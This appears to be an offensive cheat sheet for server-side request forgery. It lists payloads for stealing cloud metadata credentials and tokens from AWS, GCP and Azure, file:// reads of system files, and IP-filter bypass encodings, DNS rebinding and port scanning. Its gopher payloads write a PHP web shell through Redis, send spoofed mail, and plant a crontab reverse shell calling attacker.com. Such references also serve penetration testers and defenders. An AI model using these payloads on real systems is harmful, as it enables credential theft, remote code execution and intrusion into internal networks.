# Server-Side Request Forgery (SSRF)

## Overview

SSRF allows an attacker to induce the server to make HTTP requests to an arbitrary domain, internal service, or local resource. The server acts as a proxy, potentially bypassing firewalls and accessing internal infrastructure.

## Basic SSRF

### Direct URL Input

```
# Target fetches a URL you control
https://target.com/fetch?url=http://attacker.com/
https://target.com/proxy?url=http://127.0.0.1/admin
https://target.com/load?img=http://169.254.169.254/latest/meta-data/

# Common parameters to test
url=, uri=, path=, dest=, redirect=, target=
img=, image_url=, load=, src=, page=, feed=
domain=, host=, site=, html=, endpoint=, api=
```

### Testing for SSRF

```
# Attacker-controlled server to confirm requests
http://attacker.com/ssrf-test
http://burpcollaborator.net/

# Internal resources
http://127.0.0.1/
http://localhost/
http://127.0.0.1:8080/
http://[::1]/
http://0.0.0.0/
```

## Cloud Metadata Endpoints

### AWS (IMDSv1)

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE-NAME]
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/local-ipv4
http://169.254.169.254/latest/dynamic/instance-identity/document
```

### AWS (IMDSv2 - requires token)

```bash
# Step 1: Get token
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")

# Step 2: Use token
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

### Google Cloud (GCP)

```
# Requires header: Metadata-Flavor: Google
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
http://169.254.169.254/computeMetadata/v1/project/project-id
http://169.254.169.254/computeMetadata/v1/instance/hostname
```

### Azure

```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Requires header: Metadata: true
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

### DigitalOcean

```
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/id
http://169.254.169.254/metadata/v1/hostname
```

## Protocol Smuggling

### file://

```
file:///etc/passwd
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///proc/net/tcp
file:///C:/Windows/System32/drivers/etc/hosts
```

### gopher://

```
# HTTP request via gopher (useful for internal services)
gopher://127.0.0.1:80/_GET%20/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0a

# Redis commands via gopher
gopher://127.0.0.1:6379/_SET%20key%20value%0d%0a
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0d%0aCONFIG%20SET%20dbfilename%20shell.php%0d%0aSET%20payload%20"<?php system($_GET['cmd']); ?>"%0d%0aSAVE%0d%0a

# SMTP via gopher
gopher://127.0.0.1:25/_HELO%20attacker%0d%0aMAIL%20FROM:<attacker@evil.com>%0d%0aRCPT%20TO:<victim@target.com>%0d%0aDATA%0d%0aSubject:%20SSRF%0d%0a%0d%0aPwned%0d%0a.%0d%0a

# MySQL via gopher (authentication-less)
# Use gopherus tool to generate payloads
```

### dict://

```
dict://127.0.0.1:6379/INFO
dict://127.0.0.1:11211/stats
```

### Other Protocols

```
tftp://attacker.com/file
ldap://127.0.0.1/
ssh://127.0.0.1/
telnet://127.0.0.1:23/
```

## IP Address Filter Bypass

### Alternative Representations of 127.0.0.1

```
# Decimal
http://2130706433/          # 127*256^3 + 0*256^2 + 0*256 + 1
http://017700000001/        # Octal

# Hex
http://0x7f000001/
http://0x7f.0x0.0x0.0x1/

# Octal
http://0177.0.0.01/
http://0177.0000.0000.0001/

# Mixed notation
http://0x7f.0.0.1/
http://0177.0.0.1/

# IPv6
http://[::1]/
http://[0:0:0:0:0:0:0:1]/
http://[::ffff:127.0.0.1]/
http://[0000::1]/

# Short form
http://0/
http://127.1/
http://127.0.1/
```

### Alternative Representations of 169.254.169.254

```
http://2852039166/
http://0xa9fea9fe/
http://0251.0376.0251.0376/
http://0xa9.0xfe.0xa9.0xfe/
http://[::ffff:169.254.169.254]/
http://169.254.169.254.nip.io/
```

### DNS Rebinding

1. Set up a DNS server that alternates responses:
   - First query returns attacker IP (passes allowlist check)
   - Second query returns 127.0.0.1 (actual request hits internal)

2. Use services like:
   - `rbndr.us` (DNS rebinding as a service)
   - `1u.ms` custom DNS rebinding
   - Custom DNS server with short TTL

```
# Example using rebinder
http://7f000001.attacker.com/   # Resolves to 127.0.0.1
http://A.B.1u.ms/               # Alternates between IP A and IP B
```

### Open Redirect Chaining

```
# If target allows external URLs but blocks internal IPs:
# Find an open redirect on an allowed domain
https://allowed-domain.com/redirect?url=http://127.0.0.1/admin

# URL shortener
https://bit.ly/xxxxx -> http://169.254.169.254/
```

### Domain-Based Bypass

```
# Subdomain pointing to 127.0.0.1
http://127.0.0.1.nip.io/
http://spoofed.burpcollaborator.net/   # With DNS pointing to internal IP
http://localtest.me/                    # Resolves to 127.0.0.1
http://customer1.app.localhost/
```

### URL Parsing Confusion

```
# Credential section
http://attacker.com@127.0.0.1/
http://127.0.0.1%23@attacker.com/      # URL fragment confusion

# Backslash confusion
http://attacker.com\@127.0.0.1/

# URL encoding
http://127.0.0.1%00.attacker.com/
http://127%2e0%2e0%2e1/
```

## Blind SSRF

When you cannot see the response body.

### Detection

```
# Use out-of-band detection
http://burpcollaborator.net/
http://attacker-controlled-server.com/

# Time-based (if server hangs on unresponsive port)
http://127.0.0.1:22/       # SSH - may behave differently
http://127.0.0.1:6379/     # Redis
http://127.0.0.1:9999/     # Closed port - fast response
```

### Exploitation via Blind SSRF

```
# Port scanning (compare response times/status codes)
http://127.0.0.1:21/
http://127.0.0.1:22/
http://127.0.0.1:80/
http://127.0.0.1:443/
http://127.0.0.1:3306/
http://127.0.0.1:5432/
http://127.0.0.1:6379/
http://127.0.0.1:8080/
http://127.0.0.1:27017/

# Internal network scanning
http://10.0.0.1/
http://172.16.0.1/
http://192.0.2.1/
```

## Common SSRF Vulnerable Features

- Image/file fetching from URL (avatars, imports)
- PDF generators (HTML to PDF with embedded links)
- Webhooks (user-specified callback URLs)
- URL previews / link unfurling
- RSS/Atom feed readers
- XML parsing with external entity loading
- File imports from URL (CSV, XML, etc.)
- API integrations with configurable endpoints
- Proxy functionality

## Internal Service Exploitation

### Redis (Port 6379)

```
# Via gopher, write a crontab reverse shell
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/spool/cron/crontabs%0d%0aCONFIG%20SET%20dbfilename%20root%0d%0aSET%20x%20"\n\n*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1\n\n"%0d%0aSAVE%0d%0a
```

### Memcached (Port 11211)

```
gopher://127.0.0.1:11211/_stats%0d%0a
```

### Elasticsearch (Port 9200)

```
http://127.0.0.1:9200/_cat/indices
http://127.0.0.1:9200/_search?q=*
```

## Tools

- **SSRFmap**: Automated SSRF detection and exploitation
- **Gopherus**: Generate gopher payloads for various services
- **Burp Collaborator**: OOB detection for blind SSRF
- **interactsh**: Open-source OOB interaction server
